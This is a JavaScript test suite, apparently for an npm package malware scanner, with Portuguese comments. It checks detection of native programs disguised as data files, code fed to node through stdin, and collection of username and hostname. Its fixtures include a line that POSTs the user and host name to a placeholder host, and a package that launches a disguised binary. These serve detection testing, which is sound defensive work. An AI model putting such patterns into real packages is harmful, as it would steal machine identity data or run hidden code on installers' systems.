// Padrões de amostras publicadas entre agosto e outubro de 2026 que ficavam com nota baixa na 0.5.38: programa com nome
// de arquivo de dados (`hydration-dim-kit`, `kit-map-vim`), código entregue ao node pela entrada padrão (`exam-kit`) e
// envio do usuário e do nome da máquina (`quartz-core`). Fixtures SINTÉTICAS e inertas, nunca executadas.
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";
import { isNativeProgram, disguisedBinaries } from "../dist/native-file.js";
import { scanPackage } from "../dist/scan.js";
import { installFakeRegistry } from "./_helpers.mjs";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));
const has = (rule, cases) => { for (const code of cases) assert.ok(rules(code).has(rule), `${rule} não disparou: ${code}\n${[...rules(code)]}`); };
const hasNot = (rule, cases) => { for (const code of cases) assert.ok(!rules(code).has(rule), `${rule} disparou: ${code}`); };

/** Só o cabeçalho, seguido de zeros: nada aqui é um programa que rode. */
const head = (...bytes) => Buffer.concat([Buffer.from(bytes), Buffer.alloc(200)]);
const ELF = head(0x7f, 0x45, 0x4c, 0x46, 2, 1, 1);
const PE = Buffer.alloc(200);
PE.write("MZ", 0); PE.writeUInt32LE(0x80, 0x3c); PE.write("PE\0\0", 0x80, "latin1");

test("disguised-binary: programa de Linux, macOS ou Windows com nome de arquivo de dados", () => {
  for (const b of [ELF, PE, head(0xcf, 0xfa, 0xed, 0xfe), head(0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 2)]) assert.ok(isNativeProgram(b));
  // .class do Java, texto que começa com MZ, PNG e arquivo curto demais
  for (const b of [head(0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 0x34), Buffer.from(`MZ${"a".repeat(300)}`), head(0x89, 0x50, 0x4e, 0x47), ELF.subarray(0, 20), Buffer.alloc(0)])
    assert.ok(!isNativeProgram(b));
  const files = new Map([["dist/calc.dat", ELF], ["logo.png", PE], ["a.js.map", ELF], ["bin/esbuild", ELF], ["x.node", ELF], ["lib/x.so.8", ELF], ["win/x.exe", PE], ["y.bare", ELF], ["real.dat", Buffer.from("dados")]]);
  assert.deepEqual(disguisedBinaries(files), ["dist/calc.dat", "logo.png", "a.js.map"]);
});

test("eval: código entregue ao node pela entrada padrão", () => {
  const w = `p.stdin.write(String(code));p.stdin.end();`;
  has("eval", [
    `const p=cp.spawn("node",[],{detached:true});${w}`, `const p=spawn(process.execPath);${w}`, `const p=spawn("node",["-"]);p.stdin.end(code)`,
    `execFileSync("node",{input:code})`, `spawnSync(process.execPath,["-"],{input:code})`, `const p=spawn("/usr/bin/node",[]);${w}`,
  ]);
  hasNot("eval", [
    `const p=spawn("node",["server.js"]);${w}`, `const p=spawn("git",[]);${w}`, `spawn("node",[],{stdio:"inherit"})`, `spawnSync("node",["x.js"],{input:data})`,
    `const p=fork("./worker.js");${w}`, `const p=spawn("node",args);${w}`,
  ]);
  has("base64-decode", [`CryptoJS.DES.decrypt(a,b)`, `import C from "crypto-js";C.AES.decrypt(a,b)`]);
  hasNot("base64-decode", [`vault.decrypt(a)`, `CryptoJS.AES.encrypt(a,b)`]);
});

test("machine-id: usuário e nome da máquina no mesmo arquivo", () => {
  has("machine-id", [`const a=os.userInfo().username,b=os.hostname()`, `execSync("whoami");os.hostname()`, `import {userInfo,hostname} from "os";send(userInfo(),hostname())`]);
  hasNot("machine-id", [`os.userInfo().username`, `os.hostname()`, `execSync("whoami")`, `os.userInfo();url.hostname`, `os.userInfo();getHostname()`, `os.userInfo().homedir;${"f();".repeat(2000)}z.hostname()`]);
});

test("os três na nota: ataque em ALTO; pacote parecido e versão que já era assim, não", async () => {
  const pj = (name, version) => JSON.stringify({ name, version, repository: "x" });
  const pack = (name, versions) => Object.fromEntries(Object.entries(versions).map(([v, files]) => [v, { files: { "package.json": pj(name, v), ...files } }]));
  const run = `require("child_process").spawn(path.join(__dirname,"calc.dat"))`;
  const id = (net) => `const os=require("os");${net ? `fetch("https://exemplo.invalid/",{method:"POST",body:os.userInfo().username+os.hostname()})` : `console.log(os.userInfo().username,os.hostname())`}`;
  const reg = installFakeRegistry({
    disfarcado: pack("disfarcado", { "1.0.0": { "index.js": "module.exports=1" }, "1.0.1": { "index.js": run, "calc.dat": ELF }, "1.0.2": { "index.js": `${run}//2`, "calc.dat": ELF }, "1.0.3": { "index.js": run, "calc.dat": Buffer.concat([ELF, Buffer.from("x")]) } }),
    nativo: pack("nativo", { "1.0.0": { "index.js": "module.exports=1" }, "1.0.1": { "index.js": `require("./calc.node")`, "calc.node": ELF } }),
    quem: pack("quem", { "1.0.0": { "index.js": "module.exports=1" }, "1.0.1": { "index.js": id(true) }, "1.0.2": { "index.js": id(false) } }),
  });
  try {
    const scan = async (name, v, prev) => Object.fromEntries((await scanPackage(`${name}@${v}`, { diffAgainst: prev })).signals.map((s) => [s.id, s.points]));
    const bad = await scanPackage("disfarcado@1.0.1", { diffAgainst: "1.0.0" });
    assert.equal(bad.level, "ALTO");
    assert.match(bad.signals.find((s) => s.id === "disguised-binary").reason, /calc\.dat/);
    assert.ok(!("disguised-binary" in await scan("disfarcado", "1.0.2", "1.0.1")), "o mesmo arquivo já estava na versão anterior");
    assert.ok("disguised-binary" in await scan("disfarcado", "1.0.3", "1.0.2"), "o programa mudou de conteúdo");
    assert.ok(!("disguised-binary" in await scan("nativo", "1.0.1", "1.0.0")));
    assert.equal((await scan("quem", "1.0.1", "1.0.0"))["machine-id"], 25);
    assert.ok(!("machine-id" in await scan("quem", "1.0.2", "1.0.0")), "sem rede, só mostra na tela");
  } finally { reg.restore(); }
});
